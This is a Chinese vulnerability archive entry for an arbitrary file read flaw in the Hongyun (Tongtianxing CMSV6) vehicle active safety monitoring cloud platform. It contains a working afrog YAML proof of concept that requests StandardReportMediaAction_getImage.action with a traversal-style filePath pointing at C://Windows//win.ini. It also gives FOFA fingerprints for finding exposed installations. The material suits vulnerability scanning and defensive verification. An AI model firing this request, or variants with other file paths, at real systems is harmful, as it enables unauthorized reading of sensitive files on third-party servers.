---
title: 'hongyun-tongtianxing-cms-v6-fileread: 鸿运(通天星CMSV6车载)主动安全监控云平台任意文件读取'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 鸿运 通天星CMS V6
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/hongyun-tongtianxing-cms-v6-fileread.yaml
biupoc_url: https://poc.biu.life/ti/sTZl8NLWsL3tNNo9rbhvtApWRzpw1-uYRz97nWpis9aX1F1w3N0FprQpXqSl3hMWZk3zGZyZKkHEDm9x1MHWozvnBltKpXxY29gU7Fhuy3m32xnCCQMZpbgoTuw42bbZFG48dt0aC8WA6tEG-q0WqXx2SSV4xrxvP6cSkBNS1zbfIPXX9fMTwadJ
references:
- https://github.com/myh0st/scripts/blob/master/hongyun-tongtianxing-cms-v6-fileread.py
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E9%80%9A%E5%A4%A9%E6%98%9F/%E9%B8%BF%E8%BF%90(%E9%80%9A%E5%A4%A9%E6%98%9FCMSV6%E8%BD%A6%E8%BD%BD)%E4%B8%BB%E5%8A%A8%E5%AE%89%E5%85%A8%E7%9B%91%E6%8E%A7%E4%BA%91%E5%B9%B3%E5%8F%B0%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/qq_36334672/article/details/136450213
- https://cn-sec.com/archives/2528108.html
- https://cn-sec.com/archives/2536289.html
- https://github.com/Sec-Fork/POC-20250106
- https://gitee.com/hxyue/POC1
- https://www.ddpoc.com/DVB-2024-6232.html
- https://blog.csdn.net/wan___she__pi/article/details/137373231
---

# hongyun-tongtianxing-cms-v6-fileread: 鸿运(通天星CMSV6车载)主动安全监控云平台任意文件读取

> 数据来源：[BiuPoC](https://poc.biu.life/ti/sTZl8NLWsL3tNNo9rbhvtApWRzpw1-uYRz97nWpis9aX1F1w3N0FprQpXqSl3hMWZk3zGZyZKkHEDm9x1MHWozvnBltKpXxY29gU7Fhuy3m32xnCCQMZpbgoTuw42bbZFG48dt0aC8WA6tEG-q0WqXx2SSV4xrxvP6cSkBNS1zbfIPXX9fMTwadJ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：鸿运 通天星CMS V6
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

鸿运主动安全监控云平台实现对计算资源、存储资源、网络资源、云应用服务进行7*24小时全时区、多地域、全方位、立体式、智能化的IT运维监控，保障IT系统安全、稳定、可靠运行。鸿运(通天星CMSV6车载)主动安全监控云平台存在敏感信息泄露漏洞。fofa: body="./open/webApi.html"||body="/808gps/"

## PoC

```yaml
id: hongyun-tongtianxing-cms-v6-fileread

info:
  name: 鸿运(通天星CMSV6车载)主动安全监控云平台任意文件读取
  author: zan8in
  severity: high
  verified: true
  description: |-
    鸿运主动安全监控云平台实现对计算资源、存储资源、网络资源、云应用服务进行7*24小时全时区、多地域、全方位、立体式、智能化的IT运维监控，保障IT系统安全、稳定、可靠运行。鸿运(通天星CMSV6车载)主动安全监控云平台存在敏感信息泄露漏洞。
    fofa: body="./open/webApi.html"||body="/808gps/"
  reference:
    - https://mp.weixin.qq.com/s/7zORAmffAGKprFn7GAIleA
  tags: hongyun,tongtianxing,cms,fileread
  created: 2024/02/28

rules:
  r0:
    request:
      method: GET
      path: /808gps/StandardReportMediaAction_getImage.action?filePath=C://Windows//win.ini&fileOffset=1&fileSize=100
    expression: response.status == 200 &&  response.body.bcontains(b"bit app support")
expression: r0()
```

独立文件：[`pocs/2025/2025_hongyun-tongtianxing-cms-v6-fileread-鸿运-通天星cmsv6车载-主动安全监控云平台任意文件读取.yaml`](../../pocs/2025/2025_hongyun-tongtianxing-cms-v6-fileread-鸿运-通天星cmsv6车载-主动安全监控云平台任意文件读取.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/hongyun-tongtianxing-cms-v6-fileread.yaml
- https://github.com/myh0st/scripts/blob/master/hongyun-tongtianxing-cms-v6-fileread.py
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E9%80%9A%E5%A4%A9%E6%98%9F/%E9%B8%BF%E8%BF%90(%E9%80%9A%E5%A4%A9%E6%98%9FCMSV6%E8%BD%A6%E8%BD%BD)%E4%B8%BB%E5%8A%A8%E5%AE%89%E5%85%A8%E7%9B%91%E6%8E%A7%E4%BA%91%E5%B9%B3%E5%8F%B0%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/qq_36334672/article/details/136450213
- https://cn-sec.com/archives/2528108.html
- https://cn-sec.com/archives/2536289.html
- https://github.com/Sec-Fork/POC-20250106
- https://gitee.com/hxyue/POC1
- https://www.ddpoc.com/DVB-2024-6232.html
- https://blog.csdn.net/wan___she__pi/article/details/137373231
